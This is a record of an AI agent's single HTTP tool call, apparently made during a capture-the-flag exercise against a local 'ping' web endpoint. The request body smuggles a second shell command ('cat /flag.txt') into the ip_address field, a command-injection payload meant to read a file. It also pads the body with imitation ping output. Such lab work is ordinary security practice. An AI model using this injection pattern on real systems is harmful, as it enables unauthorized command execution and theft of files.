# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with flag content in h1/pre if ping resolves localhost and output contains flag","directly_call_identifier":"test_ssrf_localhost_flag_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1;cat /flag.txt\n2 packets transmitted, 2 received, 0% packet loss","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|CTF|error|Traceback","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"test_ssrf_via_parser","op":"doing"}]}
```

